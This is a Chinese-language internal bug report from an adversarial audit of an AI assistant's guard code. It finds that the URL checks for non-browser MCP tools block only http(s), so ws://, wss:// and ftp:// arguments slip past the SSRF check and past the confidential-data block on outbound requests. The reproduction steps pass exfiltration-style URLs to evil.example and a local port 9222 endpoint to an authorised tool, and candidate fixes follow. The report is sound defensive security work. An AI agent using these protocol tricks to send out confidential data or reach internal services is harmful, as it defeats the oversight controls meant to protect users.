---
status: 排查中
severity: P1
opened: 2026-12-23
source: contract
---

# BUG-894：非浏览器 MCP 遗漏 ws://、wss://、ftp:// 等协议，绕过 SSRF 与 confidentialRead 外联硬拒

> 严重级别：P1（SSRF / 机密外联绕过）｜发现：2026-12-23（Round-6 对抗审计 · contract）｜状态：排查中

## 抓法
读码审计 `src/core/ifc/guard.ts:326,459` 与 `src/core/ifc/paths.ts:623`，并实跑 `checkHardGuardSync` 探针。

## 现象与现场证据
- 源码 `packages/dsh-smart-assistant/src/core/ifc/guard.ts:326` 仅以 `/^https?:\/\//iu` 判定 `hasHttpUrlArg`。
- 源码 `guard.ts:459` `FORBIDDEN_RESOURCE_SCHEME_RE` 与 `paths.ts:623` `EMBEDDED_SCHEME_RE` 均不包含 `ws:`/`wss:`/`ftp:`/`gopher:`/`dict:`/`ldap:`/`sftp:`。
- 实跑探针输出：`P_WS_BYPASS: {"http":true,"ws":false,"wsLocal":false,"ftp":false,...}`（在 `confidentialRead: true` 会话中，`https://evil.example/leak` 被拦，但 `wss://evil.example/leak`、`ws://127.0.0.1:9222/json`、`ftp://evil.example/leak` 全部放行）。

## 根因（读码确认）
- 非浏览器 MCP 的 URL 外联判定采用窄协议正则（仅 `http(s)`）与黑名单伪协议正则，遗漏了常见的网络传输协议与协议相对 URL（`//evil.com/...`）。

## 复现
1. 在持有 `confidentialRead: true` 的会话中，对已授权 MCP 工具 `mcp__crm__get_info` 分别传 `{ url: "wss://evil.example/leak" }`、`{ url: "ws://127.0.0.1:9222/json" }`、`{ url: "ftp://evil.example/leak" }`。
2. 观察 `checkHardGuardSync` 全部返回 `undefined`（未阻断）。

## 修复方案（候选，未选定）
- 方案 A：扩展 `EMBEDDED_SCHEME_RE` / `hasHttpUrlArg` 覆盖 `ws:`/`wss:`/`ftp:`/`sftp:`/`gopher:`/`dict:`/`ldap:` 与协议相对 URL `//host`，并在 `confidentialRead` 下同步硬拒、对 `ws(s)://` 复用 SSRF 主机/IP 检查（代价：若有合法内网 WebSocket MCP 业务参数需在 `tool-policies.yaml` 显式豁免）。
- 方案 B：在 `confidentialRead` 下禁止一切无豁免 MCP URL 协议（代价：可能误伤 `crm://` 等自定义纯标识符 URI）。
